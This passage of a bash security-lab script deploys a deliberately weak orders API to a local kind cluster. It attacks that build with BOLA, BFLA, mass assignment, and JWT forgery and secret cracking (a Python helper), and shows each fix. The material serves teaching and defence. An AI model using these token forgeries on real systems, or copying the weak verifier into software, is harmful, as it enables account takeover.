#!/usr/bin/env bash
# Chapter 18.07: API security and DAST beyond the baseline. Tier A (kind).
#
# What it shows. A lab-only Bookstore orders API, written for this lab and not
# the guide's own orders service, is deployed three times from one source: a
# weak build, a fixed build, and a legacy build that signs tokens with a short
# shared secret. The script attacks the weak build and then repeats each
# attack against the fixed build: broken object-level authorization (BOLA),
# broken function-level authorization (BFLA), mass assignment, unbounded
# resource consumption, and four JWT flaws (alg none, RS256 to HS256 key
# confusion, a token that never expires or names another audience, and a
# guessable HMAC secret). It then runs three scanners against the weak build:
# Nuclei with templates of its own, Schemathesis from the OpenAPI document with
# two users, and the ZAP Automation Framework as an unauthenticated and then an
# authenticated active scan. Every step that attacks the weak build is
# labelled deliberate.
#
# What it creates. One namespace, p18-07-api, labelled restricted, with a
# default-deny NetworkPolicy, one ServiceAccount, two ConfigMaps, one Secret,
# three Deployments and three Services. Pods run the node image pinned by
# digest. On the machine that runs the script it downloads Nuclei and ZAP at
# pinned releases, each checked against the SHA-256 the project publishes,
# pulls the Schemathesis image by digest, and writes a work directory that it
# deletes.
#
# Where it runs. Only against a kind cluster you own: the kubectl context must
# start with kind-. Every scan targets 127.0.0.1 through kubectl port-forward,
# and the script refuses any other target. Nothing reaches a cloud. It expects
# Linux on amd64 with Docker, Java 17 or later, curl, jq, openssl, python3,
# unzip and tar. Schemathesis runs with host networking, which Docker Desktop
# does not give you on macOS. A run takes about 5 minutes on a 4 vCPU runner.
set +e

# Read a command from stdin, print it exactly as it runs, then run it.
run() { local cmd; cmd=$(cat); printf '$ %s\n' "$cmd"; eval "$cmd" 2>&1; echo; }

NS=p18-07-api
NODE_IMAGE='node:24.24.0-alpine@sha256:0b019592717d952c939500c73f855a8441f7b6d0b9ad4b4cdcaf086c7de477c4'
ST_IMAGE='schemathesis/schemathesis:4.35.3@sha256:2ecd870f728df128546c8515c75f37060879ba998c19913a5fd1fdfe631ae3b5'
NUCLEI_VERSION=3.11.1
NUCLEI_SHA256=ea63d4ae232808cd7c6bc00d0142428e231fab59dae01042246097d195835ab6
ZAP_VERSION=2.17.1
ZAP_SHA256=422ef5424c291a6ed7154894e83df3f4e6fbad511465c0ceaf0fc47b0eb24a58
WEAK=http://127.0.0.1:18081
FIXED=http://127.0.0.1:18082
LEGACY=http://127.0.0.1:18083

sha_of() { if command -v sha256sum >/dev/null; then sha256sum "$1" | cut -d' ' -f1; else shasum -a 256 "$1" | cut -d' ' -f1; fi; }

for t in curl jq openssl python3 unzip tar docker java kubectl; do
  command -v "$t" >/dev/null || { echo "missing tool: $t" >&2; exit 2; }
done
[ "$(uname -s)-$(uname -m)" = "Linux-x86_64" ] || { echo "this lab downloads Linux amd64 tools; run it on a Linux amd64 host" >&2; exit 2; }

work=$(mktemp -d) && cd "$work" || exit 1
have_cluster=0
pids=""
cleanup() {
  [ -n "$pids" ] && kill $pids >/dev/null 2>&1
  if [ "$have_cluster" = 1 ]; then
    kubectl delete ns "$NS" --ignore-not-found --wait=false >/dev/null 2>&1
  fi
  rm -rf "$work" 2>/dev/null || echo "left $work in place: some files belong to another user, remove it yourself" >&2
}
trap cleanup EXIT

echo '## step 1: the kubectl context must be a kind cluster you own'
ctx=$(kubectl config current-context 2>/dev/null)
case "$ctx" in
  kind-*) echo "context starts with kind-, going on" ;;
  *) echo "refused: kubectl context '$ctx' is not a kind cluster" >&2; exit 2 ;;
esac
have_cluster=1
echo

echo '## step 2: no p18-07 namespace from an earlier run is left'
kubectl delete ns "$NS" --ignore-not-found --wait=false >/dev/null 2>&1
for i in $(seq 1 60); do
  [ -z "$(kubectl get ns "$NS" --ignore-not-found --no-headers 2>/dev/null)" ] && break
  sleep 5
done
[ -z "$(kubectl get ns "$NS" --ignore-not-found --no-headers 2>/dev/null)" ] && echo 'none left' || { echo "$NS is still terminating; rerun later" >&2; exit 2; }
echo

# ---------------------------------------------------------------------------
# The lab's files. They are written here so the lab adds nothing else to the
# repository: the service, its OpenAPI document, and the token helper.
# ---------------------------------------------------------------------------
mkdir -p app keys tpl st

cat >app/server.js <<'SERVERJS'
'use strict';
// Lab-only stand-in for a Bookstore orders API (chapter 18.07).
// MODE=weak has the flaws the chapter attacks. MODE=fixed carries the fixes.
const http = require('http');
const crypto = require('crypto');
const fs = require('fs');

const MODE = process.env.MODE === 'fixed' ? 'fixed' : 'weak';
const AUTH = process.env.AUTH === 'hs256' ? 'hs256' : 'rs256';
const PUB = fs.readFileSync((process.env.KEYS_DIR || '/keys') + '/public.pem', 'utf8');
const HS = process.env.HS_SECRET || '';
const ISS = 'https://idp.lab.invalid/realms/bookstore';
const AUD = 'bookstore-api';
const KID = 'lab-key-1';
const OPENAPI = fs.readFileSync((process.env.APP_DIR || '/app') + '/openapi.json', 'utf8');

if (MODE === 'fixed' && AUTH === 'hs256' && Buffer.byteLength(HS) < 32) {
  console.error('refusing to start: an HS256 secret must be at least 32 bytes (RFC 7518 3.2)');
  process.exit(1);
}

const b64 = (s) => Buffer.from(s, 'base64url');
const users = {
  alice: { id: 'alice', name: 'Alice', nickname: 'ali', role: 'customer', credit: 0 },
  bob: { id: 'bob', name: 'Bob', nickname: 'bobby', role: 'customer', credit: 0 },
  carol: { id: 'carol', name: 'Carol', nickname: 'caz', role: 'admin', credit: 0 },
};
const orders = {
  1001: { id: 1001, owner: 'alice', items: ['Kubernetes in Action'], total: 42.5, status: 'paid' },
  1002: { id: 1002, owner: 'bob', items: ['The Phoenix Project'], total: 31.0, status: 'paid' },
  1003: { id: 1003, owner: 'carol', items: ['Site Reliability Engineering'], total: 55.0, status: 'paid' },
};
let nextId = 2000;

// The weak verifier: it believes the token's own header.
function verifyWeak(token) {
  const [h, p, s] = token.split('.');
  const header = JSON.parse(b64(h).toString());
  const claims = JSON.parse(b64(p).toString());
  const data = h + '.' + p;
  if (header.alg === 'none') return claims;
  if (header.alg === 'HS256') {
    const key = AUTH === 'hs256' ? HS : PUB;
    const mac = crypto.createHmac('sha256', key).update(data).digest('base64url');
    if (mac === s) return claims;
    throw new Error('bad signature');
  }
  if (header.alg === 'RS256') {
    if (crypto.verify('RSA-SHA256', Buffer.from(data), PUB, b64(s))) return claims;
    throw new Error('bad signature');
  }
  throw new Error('unsupported alg');
}

// The fixed verifier: the service decides the algorithm, the key and the claims.
function verifyFixed(token) {
  const parts = token.split('.');
  if (parts.length !== 3) throw new Error('malformed');
  const [h, p, s] = parts;
  const header = JSON.parse(b64(h).toString());
  const want = AUTH === 'hs256' ? 'HS256' : 'RS256';
  if (header.alg !== want) throw new Error('algorithm not allowed');
  if (header.typ !== 'JWT') throw new Error('wrong typ');
  if (AUTH === 'rs256' && header.kid !== KID) throw new Error('unknown kid');
  const data = h + '.' + p;
  if (want === 'HS256') {
    const mac = crypto.createHmac('sha256', HS).update(data).digest();
    const got = b64(s);
    if (got.length !== mac.length || !crypto.timingSafeEqual(got, mac)) throw new Error('bad signature');
  } else if (!crypto.verify('RSA-SHA256', Buffer.from(data), PUB, b64(s))) {
    throw new Error('bad signature');
  }
  const c = JSON.parse(b64(p).toString());
  const now = Math.floor(Date.now() / 1000);
  if (c.iss !== ISS) throw new Error('wrong iss');
  const aud = Array.isArray(c.aud) ? c.aud : [c.aud];
  if (!aud.includes(AUD)) throw new Error('wrong aud');
  if (typeof c.exp !== 'number' || c.exp <= now) throw new Error('expired');
  if (typeof c.nbf === 'number' && c.nbf > now + 30) throw new Error('not yet valid');
  if (typeof c.sub !== 'string' || !users[c.sub]) throw new Error('unknown subject');
  return c;
}

function send(res, code, body, ctype) {
  const out = typeof body === 'string' ? body : JSON.stringify(body);
  res.writeHead(code, { 'Content-Type': ctype || 'application/json', 'Cache-Control': 'no-store', 'X-Content-Type-Options': 'nosniff' });
  res.end(out);
}

function readBody(req, limit) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let n = 0;
    let over = false;
    req.on('data', (c) => {
      n += c.length;
      if (limit && n > limit) { over = true; return; } // keep nothing past the cap
      chunks.push(c);
    });
    req.on('end', () => (over ? reject(Object.assign(new Error('too large'), { code: 413 })) : resolve(Buffer.concat(chunks).toString())));
    req.on('error', reject);
  });
}

async function handle(req, res) {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname;
  const routes = [
    [/^\/healthz$/, ['GET']], [/^\/openapi\.json$/, ['GET']], [/^\/api\/me$/, ['GET', 'PATCH']],
    [/^\/api\/books$/, ['GET']], [/^\/api\/orders$/, ['GET', 'POST']], [/^\/api\/orders\/\d+$/, ['GET']],
    [/^\/api\/admin\/orders$/, ['GET']], [/^\/api\/admin\/orders\/\d+$/, ['DELETE']],
  ];
  for (const [re, methods] of routes) {
    if (re.test(path) && !methods.includes(req.method)) {
      res.setHeader('Allow', methods.join(', '));
      return send(res, 405, { error: 'method not allowed' });
    }
  }
  if (path === '/healthz') return send(res, 200, { status: 'ok' });
  if (path === '/openapi.json') return send(res, 200, OPENAPI);

  const m = /^Bearer (.+)$/.exec(req.headers.authorization || '');
  if (!m) return send(res, 401, { error: 'authentication required' });
  let claims;
  try { claims = MODE === 'fixed' ? verifyFixed(m[1]) : verifyWeak(m[1]); }
  catch (e) { return send(res, 401, { error: 'invalid token' }); }
  const me = users[claims.sub];
  if (!me) return send(res, 401, { error: 'unknown subject' });

  if (path === '/api/me' && req.method === 'GET') return send(res, 200, me);
  if (path === '/api/me' && req.method === 'PATCH') {
    let body;
    try { body = JSON.parse(await readBody(req, MODE === 'fixed' ? 4096 : 0) || '{}'); }
    catch (e) { return e.code === 413 ? send(res, 413, { error: 'body too large' }) : send(res, 400, { error: 'invalid json' }); }
    if (MODE === 'fixed') {
      const allowed = ['name', 'nickname'];
      if (typeof body !== 'object' || body === null || Array.isArray(body)) return send(res, 400, { error: 'object expected' });
      const extra = Object.keys(body).filter((k) => !allowed.includes(k));
      if (extra.length) return send(res, 400, { error: 'unknown or read-only field: ' + extra[0] });
      if ('name' in body && (typeof body.name !== 'string' || body.name.length > 80)) return send(res, 400, { error: 'invalid name' });
      if ('nickname' in body && (typeof body.nickname !== 'string' || body.nickname.length > 40)) return send(res, 400, { error: 'invalid nickname' });
    }
    Object.assign(me, body);
    return send(res, 200, me);
  }

  if (path === '/api/books' && req.method === 'GET') {
    let limit = url.searchParams.has('limit') ? Number(url.searchParams.get('limit')) : 20;
    if (MODE === 'fixed' && !(Number.isInteger(limit) && limit >= 1 && limit <= 100)) return send(res, 400, { error: 'limit must be an integer from 1 to 100' });
    // Lab safety valve so the demo cannot exhaust the node. It is not a control.
    if (MODE === 'weak' && limit > 300000) limit = 300000;
    const items = Array.from(new Array(limit), (_, i) => ({ id: i + 1, title: 'Book ' + (i + 1), price: 9.99 }));
    return send(res, 200, items);
  }

  if (path === '/api/orders' && req.method === 'GET') {
    return send(res, 200, Object.values(orders).filter((o) => o.owner === me.id));
  }
  if (path === '/api/orders' && req.method === 'POST') {
    let body;
    try { body = JSON.parse(await readBody(req, MODE === 'fixed' ? 4096 : 0) || '{}'); }
    catch (e) { return e.code === 413 ? send(res, 413, { error: 'body too large' }) : send(res, 400, { error: 'invalid json' }); }
    if (MODE === 'fixed') {
      if (body && typeof body === 'object' && Object.keys(body).some((k) => k !== 'items')) return send(res, 400, { error: 'unknown field' });
      const ok = body && Array.isArray(body.items) && body.items.length >= 1 && body.items.length <= 20 && body.items.every((t) => typeof t === 'string' && t.length >= 1 && t.length <= 120);
      if (!ok) return send(res, 400, { error: 'items must be 1 to 20 strings' });
    }
    const o = { id: ++nextId, owner: me.id, items: body.items.map(String), total: body.items.length * 10, status: 'new' };
    orders[o.id] = o;
    return send(res, 201, o);
  }
  let g = /^\/api\/orders\/(\d+)$/.exec(path);
  if (g && req.method === 'GET') {
    const o = orders[g[1]];
    if (!o) return send(res, 404, { error: 'not found' });
    if (MODE === 'fixed' && o.owner !== me.id) return send(res, 404, { error: 'not found' });
    return send(res, 200, o);
  }

  if (path === '/api/admin/orders' && req.method === 'GET') {
    if (MODE === 'fixed' && me.role !== 'admin') return send(res, 403, { error: 'admin only' });
    return send(res, 200, Object.values(orders));
  }
  g = /^\/api\/admin\/orders\/(\d+)$/.exec(path);
  if (g && req.method === 'DELETE') {
    if (MODE === 'fixed' && me.role !== 'admin') return send(res, 403, { error: 'admin only' });
    if (!orders[g[1]]) return send(res, 404, { error: 'not found' });
    delete orders[g[1]];
    return send(res, 200, { deleted: Number(g[1]) });
  }
  return send(res, 404, { error: 'not found' });
}

http.createServer((req, res) => {
  handle(req, res).then(() => {
    console.log(JSON.stringify({ m: req.method, p: req.url.split('?')[0], s: res.statusCode }));
  }).catch((e) => {
    console.log(JSON.stringify({ m: req.method, p: req.url.split('?')[0], s: 500, e: String(e.message) }));
    if (!res.headersSent) send(res, 500, { error: 'internal error' }); else res.end();
  });
}).listen(Number(process.env.PORT) || 8080, '0.0.0.0', () => console.log(JSON.stringify({ started: MODE, auth: AUTH })));

process.on('uncaughtException', (e) => console.log(JSON.stringify({ uncaught: String(e.message) })));
SERVERJS

cat >app/openapi.json <<'OPENAPIJSON'
{
  "openapi": "3.0.3",
  "info": { "title": "Bookstore orders API (lab)", "version": "1.0.0" },
  "security": [ { "bearer": [] } ],
  "paths": {
    "/api/books": {
      "get": {
        "operationId": "listBooks",
        "parameters": [ { "name": "limit", "in": "query", "required": false, "schema": { "type": "integer", "minimum": 1, "maximum": 100, "default": 20 } } ],
        "responses": {
          "200": { "description": "books", "content": { "application/json": { "schema": { "type": "array", "items": { "$ref": "#/components/schemas/Book" } } } } },
          "400": { "$ref": "#/components/responses/Error" },
          "401": { "$ref": "#/components/responses/Error" }
        }
      }
    },
    "/api/orders": {
      "get": {
        "operationId": "listOrders",
        "responses": {
          "200": { "description": "the caller's orders", "content": { "application/json": { "schema": { "type": "array", "items": { "$ref": "#/components/schemas/Order" } } } } },
          "401": { "$ref": "#/components/responses/Error" }
        }
      },
      "post": {
        "operationId": "createOrder",
        "requestBody": { "required": true, "content": { "application/json": { "schema": { "$ref": "#/components/schemas/NewOrder" } } } },
        "responses": {
          "201": { "description": "created", "content": { "application/json": { "schema": { "$ref": "#/components/schemas/Order" } } } },
          "400": { "$ref": "#/components/responses/Error" },
          "401": { "$ref": "#/components/responses/Error" },
          "413": { "$ref": "#/components/responses/Error" }
        }
      }
    },
    "/api/orders/{id}": {
      "get": {
        "operationId": "getOrder",
        "parameters": [ { "name": "id", "in": "path", "required": true, "schema": { "type": "integer", "minimum": 1 } } ],
        "responses": {
          "200": { "description": "one order", "content": { "application/json": { "schema": { "$ref": "#/components/schemas/Order" } } } },
          "401": { "$ref": "#/components/responses/Error" },
          "404": { "$ref": "#/components/responses/Error" }
        }
      }
    }
  },
  "components": {
    "securitySchemes": { "bearer": { "type": "http", "scheme": "bearer", "bearerFormat": "JWT" } },
    "responses": {
      "Error": { "description": "error", "content": { "application/json": { "schema": { "type": "object", "required": ["error"], "properties": { "error": { "type": "string" } } } } } }
    },
    "schemas": {
      "Book": { "type": "object", "required": ["id", "title", "price"], "properties": { "id": { "type": "integer" }, "title": { "type": "string" }, "price": { "type": "number" } } },
      "NewOrder": { "type": "object", "required": ["items"], "additionalProperties": false, "properties": { "items": { "type": "array", "minItems": 1, "maxItems": 20, "items": { "type": "string", "minLength": 1, "maxLength": 120 } } } },
      "Order": { "type": "object", "required": ["id", "owner", "items", "total", "status"], "properties": { "id": { "type": "integer" }, "owner": { "type": "string" }, "items": { "type": "array", "items": { "type": "string" } }, "total": { "type": "number" }, "status": { "type": "string" } } }
    }
  }
}
OPENAPIJSON

cat >jwtlab.py <<'JWTLABPY'
"""Token helper for lab 18-07: mint tokens as the lab's identity provider, and
build the tampered tokens the chapter sends to the lab service."""
import base64, hashlib, hmac, json, subprocess, sys, time

ISS = "https://idp.lab.invalid/realms/bookstore"
AUD = "bookstore-api"


def b64(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def enc(obj):
    return b64(json.dumps(obj, separators=(",", ":")).encode())


def claims(sub, exp_in=3600, aud=AUD):
    now = int(time.time())
    return {"iss": ISS, "aud": aud, "sub": sub, "iat": now, "exp": now + exp_in}


def rs256(sub, key, exp_in=3600, aud=AUD):
    head = enc({"alg": "RS256", "typ": "JWT", "kid": "lab-key-1"})
    data = head + "." + enc(claims(sub, exp_in, aud))
    sig = subprocess.run(["openssl", "dgst", "-sha256", "-sign", key], input=data.encode(), capture_output=True, check=True).stdout
    return data + "." + b64(sig)


def hs256(sub, secret, exp_in=3600):
    data = enc({"alg": "HS256", "typ": "JWT"}) + "." + enc(claims(sub, exp_in))
    return data + "." + b64(hmac.new(secret, data.encode(), hashlib.sha256).digest())


def none(sub):
    return enc({"alg": "none", "typ": "JWT"}) + "." + enc(claims(sub)) + "."


def confusion(sub, pubpem):
    return hs256(sub, pubpem)


def crack(token, words):
    head, body, sig = token.split(".")
    want = sig
    for w in open(words).read().split():
        mac = b64(hmac.new(w.encode(), (head + "." + body).encode(), hashlib.sha256).digest())
        if mac == want:
            return w
    return None


if __name__ == "__main__":
    cmd, args = sys.argv[1], sys.argv[2:]
    if cmd == "rs256":        # rs256 SUB KEY [EXP_SECONDS] [AUD]
        print(rs256(args[0], args[1], int(args[2]) if len(args) > 2 else 3600, args[3] if len(args) > 3 else AUD))
    elif cmd == "hs256":      # hs256 SUB SECRET
        print(hs256(args[0], args[1].encode()))
    elif cmd == "none":       # none SUB
        print(none(args[0]))
    elif cmd == "confusion":  # confusion SUB PUBLIC_KEY_FILE
        print(confusion(args[0], open(args[1], "rb").read()))
    elif cmd == "decode":     # decode TOKEN: print the header and the claims
        for part in args[0].split(".")[:2]:
            print(json.dumps(json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))), separators=(",", ":")))
    elif cmd == "crack":      # crack TOKEN WORDLIST
        w = crack(args[0], args[1])
        print("secret found: " + w if w else "secret not in the wordlist")
JWTLABPY

echo '## step 3: download the scanners at pinned releases and check each against its published SHA-256'
run <<CMD
curl -fsSL -o nuclei.zip https://github.com/projectdiscovery/nuclei/releases/download/v${NUCLEI_VERSION}/nuclei_${NUCLEI_VERSION}_linux_amd64.zip
curl -fsSL -o nuclei_checksums.txt https://github.com/projectdiscovery/nuclei/releases/download/v${NUCLEI_VERSION}/nuclei_${NUCLEI_VERSION}_checksums.txt
echo "published: \$(grep linux_amd64.zip nuclei_checksums.txt | cut -d' ' -f1)"
echo "pinned:    ${NUCLEI_SHA256}"
echo "computed:  \$(sha_of nuclei.zip)"
[ "\$(sha_of nuclei.zip)" = "${NUCLEI_SHA256}" ] && unzip -oq nuclei.zip nuclei && ./nuclei -version 2>&1 | grep -o 'v[0-9.]*' | head -1
CMD
run <<CMD
curl -fsSL -o zap.tar.gz https://github.com/zaproxy/zaproxy/releases/download/v${ZAP_VERSION}/ZAP_${ZAP_VERSION}_Linux.tar.gz
curl -fsSL https://raw.githubusercontent.com/zaproxy/zap-admin/master/ZapVersions.xml | grep -A3 'ZAP_${ZAP_VERSION}_Linux.tar.gz' | grep -o 'SHA-256:[0-9a-f]*'
echo "pinned:    SHA-256:${ZAP_SHA256}"
echo "computed:  SHA-256:\$(sha_of zap.tar.gz)"
[ "\$(sha_of zap.tar.gz)" = "${ZAP_SHA256}" ] && tar -xzf zap.tar.gz && ls -d ZAP_${ZAP_VERSION}
java -XshowSettings:properties -version 2>&1 | grep 'java.specification.version'
CMD
[ -x nuclei ] && [ -d "ZAP_${ZAP_VERSION}" ] || { echo "a download did not match its published SHA-256; stopping" >&2; exit 2; }

echo '## step 4: the lab namespace, labelled restricted, with a default-deny policy'
cat >namespace.yaml <<YAML
apiVersion: v1
kind: Namespace
metadata:
  name: ${NS}
  labels:
    pod-security.kubernetes.io/enforce: restricted
    pod-security.kubernetes.io/enforce-version: v1.37
    pod-security.kubernetes.io/audit: restricted
    pod-security.kubernetes.io/audit-version: v1.37
    pod-security.kubernetes.io/warn: restricted
    pod-security.kubernetes.io/warn-version: v1.37
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny
  namespace: ${NS}
spec:
  podSelector: {}
  policyTypes: [Ingress, Egress]
---
apiVersion: v1
kind: ServiceAccount
metadata:
  name: api
  namespace: ${NS}
automountServiceAccountToken: false
YAML
run <<'CMD'
cat namespace.yaml
kubectl apply -f namespace.yaml
CMD

echo '## step 5: the lab identity provider: a throwaway RSA key, a public key for the service, a weak shared secret'
openssl genrsa -out keys/private.pem 2048 2>/dev/null
openssl rsa -in keys/private.pem -pubout -out keys/public.pem 2>/dev/null
printf 'password\n123456\nsecret\nletmein\nbookstore\nadmin\nqwerty\nbooks2020\n' >words.txt
LEGACY_SECRET=bookstore
run <<'CMD'
kubectl -n p18-07-api create configmap api-code --from-file=server.js=app/server.js --from-file=openapi.json=app/openapi.json
kubectl -n p18-07-api create configmap api-keys --from-file=public.pem=keys/public.pem
kubectl -n p18-07-api create secret generic legacy-hmac --from-literal=secret="$LEGACY_SECRET"
CMD

# One Deployment and one Service per build. The baseline of the guide's
# chapter 01.01 is in every one, and the image is pinned by digest.
deploy_yaml() { # NAME MODE AUTH
  local name=$1 mode=$2 auth=$3 secret=''
  if [ "$auth" = hs256 ]; then
    secret='
            - name: HS_SECRET
              valueFrom:
                secretKeyRef:
                  name: legacy-hmac
                  key: secret'
  fi
  cat <<YAML
apiVersion: apps/v1
kind: Deployment
metadata:
  name: ${name}
  namespace: ${NS}
  labels:
    app.kubernetes.io/name: ${name}
spec:
  replicas: 1
  selector:
    matchLabels:
      app.kubernetes.io/name: ${name}
  template:
    metadata:
      labels:
        app.kubernetes.io/name: ${name}
    spec:
      serviceAccountName: api
      automountServiceAccountToken: false
      securityContext:
        runAsNonRoot: true
        runAsUser: 1000
        runAsGroup: 1000
        seccompProfile:
          type: RuntimeDefault
      containers:
        - name: app
          image: ${NODE_IMAGE}
          command: ["node", "/app/server.js"]
          env:
            - name: MODE
              value: ${mode}
            - name: AUTH
              value: ${auth}${secret}
          ports:
            - containerPort: 8080
              name: http
          readinessProbe:
            httpGet:
              path: /healthz
              port: http
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
          resources:
            requests:
              cpu: 50m
              memory: 64Mi
            limits:
              memory: 256Mi
          volumeMounts:
            - name: tmp
              mountPath: /tmp
            - name: code
              mountPath: /app
              readOnly: true
            - name: keys
              mountPath: /keys
              readOnly: true
      volumes:
        - name: tmp
          emptyDir: {}
        - name: code
          configMap:
            name: api-code
        - name: keys
          configMap:
            name: api-keys
---
apiVersion: v1
kind: Service
metadata:
  name: ${name}
  namespace: ${NS}
spec:
  selector:
    app.kubernetes.io/name: ${name}
  ports:
    - name: http
      port: 8080
      targetPort: http
YAML
}
deploy_yaml api-weak weak rs256 >api-weak.yaml
deploy_yaml api-fixed fixed rs256 >api-fixed.yaml
deploy_yaml api-legacy weak hs256 >api-legacy.yaml

echo '## step 6: deploy the weak build, the fixed build and the legacy build'
run <<'CMD'
cat api-weak.yaml
kubectl apply -f api-weak.yaml -f api-fixed.yaml -f api-legacy.yaml
CMD
run <<'CMD'
kubectl -n p18-07-api wait --for=condition=Available deployment --all --timeout=240s
kubectl -n p18-07-api get pods
CMD
run <<'CMD'
kubectl -n p18-07-api exec deploy/api-weak -- id
CMD

echo '## step 7: reach each build through kubectl port-forward on 127.0.0.1 only'
kubectl -n "$NS" port-forward svc/api-weak 18081:8080 >/dev/null 2>&1 &
pids="$pids $!"
kubectl -n "$NS" port-forward svc/api-fixed 18082:8080 >/dev/null 2>&1 &
pids="$pids $!"
kubectl -n "$NS" port-forward svc/api-legacy 18083:8080 >/dev/null 2>&1 &
pf_legacy=$!
pids="$pids $pf_legacy"
for u in "$WEAK" "$FIXED" "$LEGACY"; do
  curl -s --fail --retry 20 --retry-delay 1 --retry-all-errors --output /dev/null "$u/healthz" || echo "no answer from $u" >&2
done
run <<'CMD'
for u in $WEAK $FIXED $LEGACY; do curl -s $u/healthz; echo; done
CMD

PY="python3 -I $work/jwtlab.py"
ALICE=$($PY rs256 alice keys/private.pem)
BOB=$($PY rs256 bob keys/private.pem)
CAROL=$($PY rs256 carol keys/private.pem)

echo '## step 8: tokens as the identity provider issues them (claims shown, signatures not)'
run <<'CMD'
$PY decode "$ALICE"
CMD

req() { curl -s -o /dev/null -w '%{http_code}\n' "$@"; }

echo '## part 1: broken object-level authorization (BOLA, API1:2023)'
echo '## step 9: deliberate: alice asks the weak build for bob'"'"'s order, then for her own'
run <<'CMD'
curl -s -H "Authorization: Bearer $ALICE" $WEAK/api/orders/1002
echo
curl -s -H "Authorization: Bearer $ALICE" $WEAK/api/orders/1001
CMD
echo '## step 10: the same request against the fixed build, which compares the order owner with the token subject'
run <<'CMD'
curl -s -w ' [%{http_code}]\n' -H "Authorization: Bearer $ALICE" $FIXED/api/orders/1002
curl -s -w ' [%{http_code}]\n' -H "Authorization: Bearer $ALICE" $FIXED/api/orders/1001
CMD
echo '## step 11: the check, as it is written in the two builds'
run <<'CMD'
grep -n "const o = orders\[g\[1\]\]" -A3 app/server.js
CMD

echo '## part 2: broken function-level authorization (BFLA, API5:2023)'
echo '## step 12: deliberate: a customer token reaches the admin list on the weak build, and deletes an order'
run <<'CMD'
curl -s -o /dev/null -w 'admin list as alice: %{http_code}\n' -H "Authorization: Bearer $ALICE" $WEAK/api/admin/orders
curl -s -X DELETE -w ' [%{http_code}]\n' -H "Authorization: Bearer $ALICE" $WEAK/api/admin/orders/1003
CMD
echo '## step 13: the fixed build checks the role the server holds for the caller'
run <<'CMD'
curl -s -w ' [%{http_code}]\n' -H "Authorization: Bearer $ALICE" $FIXED/api/admin/orders
curl -s -o /dev/null -w 'admin list as carol: %{http_code}\n' -H "Authorization: Bearer $CAROL" $FIXED/api/admin/orders
CMD

echo '## part 3: mass assignment (API3:2023, broken object property level authorization)'
echo '## step 14: deliberate: alice patches her profile with fields she should not control'
run <<'CMD'
curl -s -X PATCH -H "Authorization: Bearer $ALICE" -d '{"name":"Alice","role":"admin","credit":1000000}' $WEAK/api/me
echo
curl -s -H "Authorization: Bearer $ALICE" $WEAK/api/me
CMD
echo '## step 15: the fixed build accepts an allow-list of fields and refuses the rest'
run <<'CMD'
curl -s -X PATCH -w ' [%{http_code}]\n' -H "Authorization: Bearer $ALICE" -d '{"name":"Alice","role":"admin","credit":1000000}' $FIXED/api/me
curl -s -X PATCH -w ' [%{http_code}]\n' -H "Authorization: Bearer $ALICE" -d '{"nickname":"ali2"}' $FIXED/api/me
CMD

echo '## part 4: unrestricted resource consumption (API4:2023)'
echo '## step 16: deliberate: one request asks the weak build for 200000 books'
run <<'CMD'
curl -s -o /dev/null -w 'status %{http_code}, %{size_download} bytes\n' -H "Authorization: Bearer $ALICE" "$WEAK/api/books?limit=200000"
curl -s -o /dev/null -w 'status %{http_code}, %{size_download} bytes\n' -H "Authorization: Bearer $ALICE" "$WEAK/api/books?limit=20"
CMD
echo '## step 17: the fixed build validates the page size, and caps the request body'
run <<'CMD'
curl -s -w ' [%{http_code}]\n' -H "Authorization: Bearer $ALICE" "$FIXED/api/books?limit=200000"
curl -s -o /dev/null -w 'limit=100: status %{http_code}, %{size_download} bytes\n' -H "Authorization: Bearer $ALICE" "$FIXED/api/books?limit=100"
head -c 100000 /dev/zero | tr '\0' 'a' | sed 's/^/{"name":"/; s/$/"}/' >big-body.json
curl -s -o /dev/null -w 'body of 100000 bytes, weak: %{http_code}\n' -X PATCH -H "Authorization: Bearer $ALICE" --data-binary @big-body.json $WEAK/api/me
curl -s -w ' body of 100000 bytes, fixed [%{http_code}]\n' -X PATCH -H "Authorization: Bearer $ALICE" --data-binary @big-body.json $FIXED/api/me
CMD

echo '## part 5: JWT flaws'
echo '## step 18: deliberate: an unsigned token (alg none) naming carol, the admin'
run <<'CMD'
NONE=$($PY none carol)
$PY decode "$NONE"
echo "weak:  $(req -H "Authorization: Bearer $NONE" $WEAK/api/admin/orders)"
echo "fixed: $(req -H "Authorization: Bearer $NONE" $FIXED/api/admin/orders)"
CMD
echo '## step 19: deliberate: key confusion, an HS256 token signed with the RSA public key as the secret'
run <<'CMD'
CONF=$($PY confusion carol keys/public.pem)
$PY decode "$CONF"
echo "weak:  $(req -H "Authorization: Bearer $CONF" $WEAK/api/admin/orders)"
echo "fixed: $(req -H "Authorization: Bearer $CONF" $FIXED/api/admin/orders)"
CMD
echo '## step 20: deliberate: a token that expired 100 seconds ago, and one issued for another audience'
run <<'CMD'
OLD=$($PY rs256 alice keys/private.pem -100)
OTHER=$($PY rs256 alice keys/private.pem 3600 other-api)
echo "expired:        weak $(req -H "Authorization: Bearer $OLD" $WEAK/api/me), fixed $(req -H "Authorization: Bearer $OLD" $FIXED/api/me)"
echo "other audience: weak $(req -H "Authorization: Bearer $OTHER" $WEAK/api/me), fixed $(req -H "Authorization: Bearer $OTHER" $FIXED/api/me)"
CMD
echo '## step 21: the fixed verifier, as written: algorithm, type, key id, signature, then the claims'
run <<'CMD'
sed -n '/^function verifyFixed/,/^}/p' app/server.js
CMD

echo '## step 22: deliberate: the legacy build signs with a shared secret. Capture one token, guess the secret from a wordlist'
run <<'CMD'
LEG=$($PY hs256 alice "$LEGACY_SECRET")
$PY decode "$LEG"
$PY crack "$LEG" words.txt
CMD
echo '## step 23: deliberate: with the secret, forge a token for carol and use it'
run <<'CMD'
FORGED=$($PY hs256 carol "$LEGACY_SECRET")
echo "forged token on the legacy build: $(req -H "Authorization: Bearer $FORGED" $LEGACY/api/admin/orders)"
CMD
echo '## step 24: rotate the secret to 32 random bytes; the old secret and the wordlist no longer work'
NEWSECRET=$(openssl rand -hex 32)
run <<'CMD'
kubectl -n p18-07-api create secret generic legacy-hmac --from-literal=secret="$NEWSECRET" --dry-run=client -o yaml | kubectl apply -f -
